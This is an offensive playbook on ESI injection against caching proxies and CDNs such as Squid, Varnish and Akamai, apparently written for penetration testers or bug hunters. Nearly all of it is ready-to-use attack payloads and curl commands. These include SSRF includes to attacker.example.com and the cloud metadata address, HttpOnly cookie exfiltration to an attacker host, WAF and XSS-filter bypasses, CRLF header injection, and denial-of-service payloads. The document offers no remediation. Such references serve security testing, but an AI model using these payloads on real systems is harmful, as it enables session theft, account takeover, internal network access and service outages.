# ESI Injection: SSRF, Cookie Theft, XSS, and DoS via HTTP Surrogates

Severity: P2 High — HttpOnly bypass, SSRF from surrogate network, account takeover chain
CVE: CVE-2018-1000024, CVE-2018-1000027 (Squid DoS)

## Overview

ESI injection targets HTTP surrogates (reverse proxies, load balancers, caching servers). User input reflected without sanitization → surrogate evaluates injected ESI tags as legitimate. Surrogates can't distinguish legitimate from attacker-injected ESI. Enables: SSRF from surrogate's network position, HttpOnly cookie theft, XSS filter bypass, response header injection, DoS.

ESI executes at caching/proxy layer — not in browser. This bypasses HttpOnly: cookies read server-side before browser enforcement applies.

ESI tags injectable in JSON, CSV, non-HTML content types (no HTML encoding applied).

---

## Indicators of Vulnerability

```http
# Probe: inject ESI comment + invalid ESI tag
GET /?param=aaa<!--esi-->bbb<!--esx-->ccc HTTP/1.1

# Vulnerable response: aaabbb<!--esx-->ccc
# <!--esi--> stripped by ESI engine; <!--esx--> (invalid) remains
# Selective removal confirms active ESI processing
```

```bash
curl -sI https://target.example.com | grep -iE "surrogate-control|x-cache|via|x-cdn|x-akamai"
# Surrogate-Control: content="ESI/1.0" = explicit ESI capability
# Via: headers reveal intermediate proxies (Squid, Varnish)
```

---

## Vendor Feature Matrix

| Software | Includes | Vars | Cookies | Upstream Headers Required | Host Whitelist |
|----------------|----------|------|---------|--------------------------|----------------|
| Squid3 | Yes | Yes | Yes | Yes | No |
| Varnish Cache | Yes | No | No | Yes | Yes |
| Fastly | Yes | No | No | No | Yes |
| Akamai ETS | Yes | Yes | Yes | No | No |
| NodeJS esi | Yes | Yes | Yes | No | No |
| NodeJS nodesi | Yes | No | No | No | Optional |

Notes:
- Varnish: restricts `<esi:include>` to upstream VCL server (no arbitrary SSRF); requires first char to be `<` unless `ESI_DISABLE_XML_CHECK` set
- Squid3 (Debian/Ubuntu): ESI enabled by default

---

## Variant 1: SSRF via ESI Include

```http
# Confirm SSRF via callback
GET /?param=<esi:include src="http://attacker.example.com/callback" /> HTTP/1.1
# Surrogate fetches callback — confirms SSRF

# Pivot to internal metadata
GET /?param=<esi:include src="http://169.254.169.254/latest/meta-data/" /> HTTP/1.1
# Response inlined into page

# XSS via external include (no Vars needed)
# <esi:include src="http://attacker.example.com/xss.html" />
# xss.html: <script>alert(document.domain)</script>
```

```bash
curl "https://target.example.com/page?param=<esi:include%20src='http://UNIQUE-ID.oast.pro/esi-test'%20/>"
```

---

## Variant 2: HttpOnly Cookie Theft via ESI Variables

`$(HTTP_COOKIE)` → surrogate reads cookies server-side → HttpOnly irrelevant.

Applies to: Squid, Akamai ETS, NodeJS esi (Varnish/Fastly don't support Vars).

```http
GET /?param=<!--esi $(HTTP_COOKIE) --> HTTP/1.1
Cookie: session=abc123; csrf_token=xyz789; __Host-auth=secret
# Response body: session=abc123; csrf_token=xyz789; __Host-auth=secret
```

```html
<!-- Squid: exfiltrate via SSRF include -->
<esi:include src="http://attacker.example.com/$(HTTP_COOKIE)"/>

<!-- Akamai ETS: specific cookie -->
<esi:include src="http://attacker.example.com/$(HTTP_COOKIE{'JSESSIONID'})"/>
```

Other variables:
```
$(HTTP_HOST), $(HTTP_REFERER), $(HTTP_USER_AGENT), $(QUERY_STRING{paramName})
```

---

## Variant 3: WAF Bypass via ESI Comment Syntax

WAF rules match `<esi:include`, `<esi:vars` — ESI comment `<!--esi ... -->` commonly escapes these.

```http
# Blocked (WAF matches <esi:include)
GET /?param=<esi:include src="http://attacker.example.com/" /> HTTP/1.1
# 403 Forbidden

# Bypass via comment syntax
GET /?param=<!--esi $(HTTP_COOKIE) --> HTTP/1.1
# WAF doesn't match <!--esi; ESI engine processes $(HTTP_COOKIE)

# Double URL encode bypass
GET /?param=<!--esi $url_decode($url_decode('%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E')) --> HTTP/1.1
# WAF sees encoded payload; ESI decodes twice → <script>alert(1)</script>

# QUERY_STRING variable injection
GET /?showFooter=<!--esi $(QUERY_STRING{countryCode}) -->&countryCode=<script>alert(1)</script> HTTP/1.1
```

---

## Variant 4: Content-Type Override for JSON Endpoint XSS (Akamai-specific)

```http
# Normal JSON — script inert
GET /api/profile?callback=<!--esi <script>alert(1)</script> --> HTTP/1.1
# Content-Type: application/json — browser treats as data

# Bypass: override Content-Type to text/html
GET /api/profile?callback=<!--esi $add_header('Content-Type','text/html') <script>alert(1)</script> --> HTTP/1.1
# Content-Type: text/html ← overridden; XSS executes
```

Other Akamai ESI functions: `$url_decode()`, `$set_response_code()`

---

## Variant 5: XSS Filter Bypass via ESI Variable Reconstruction

```html
<!-- Store fragment in ESI variable; filter sees only innocuous parts -->
<esi:assign name="var1" value="cript" />
<s$(var1)>alert(/XSS/)</s$(var1)>
<!-- ESI assembles: <script>alert(/XSS/)</script> -->
```

---

## Variant 6: CRLF Header Injection via Varnish ESI (patched Feb 2018)

```html
<!-- Varnish doesn't escape CRLF in src attribute -->
<esi:include src="http://backend.internal/%0d%0aX-Forwarded-For:%20127.0.0.1%0d%0aX-Internal-Access:%20true" />
<!-- Injects arbitrary headers into Varnish's outbound request -->
```

---

## Variant 7: DoS via Parser Exploits

**Squid DoS (CVE-2018-1000024, CVE-2018-1000027):** Malformed ESI tags → null pointer dereference. Patched Jan 2018 (Squid 3.5.27+, 4.0.22+).

```html
<esi:include src="http://attacker.example.com/"/><!--esi-->
```

**Akamai ETS Billion Laughs:** `dca="xslt"` + malicious XSLT with recursive entity expansion → memory exhaustion.

```html
<esi:include src="http://attacker.example.com/poc.xml" dca="xslt" stylesheet="http://attacker.example.com/billion-laughs.xsl" />
```

---

## Validation

```bash
# Confirm ESI processing
curl -s "https://target.example.com/page?q=aaa<!--esi-->bbb<!--esx-->ccc" | grep -o "aaa.*ccc"
# Vulnerable: aaabbb<!--esx-->ccc

# Confirm SSRF callback
curl -s "https://target.example.com/page?q=<esi:include%20src='http://UNIQUE-ID.oast.pro/esi-confirm'%20/>"

# Confirm HttpOnly bypass
curl -s "https://target.example.com/page?q=<!--esi+\$(HTTP_COOKIE)+-->" \
  -H "Cookie: session=ABC123_HTTONLY_TEST"
# If response contains ABC123_HTTONLY_TEST — HttpOnly bypass confirmed
```

---

## Key Takeaways

- ESI is server-side — CSP and HttpOnly provide no protection
- `$(HTTP_COOKIE)` reads HttpOnly cookies at proxy layer before browser enforcement
- Vendor matrix determines which variants apply — always ID surrogate first
- WAF rules targeting `<esi:` prefix insufficient — comment syntax bypasses them
- Any reflected parameter in scope, including JSON/CSV responses
- Systemic: ESI injection on one endpoint → test all subdomains on same caching layer
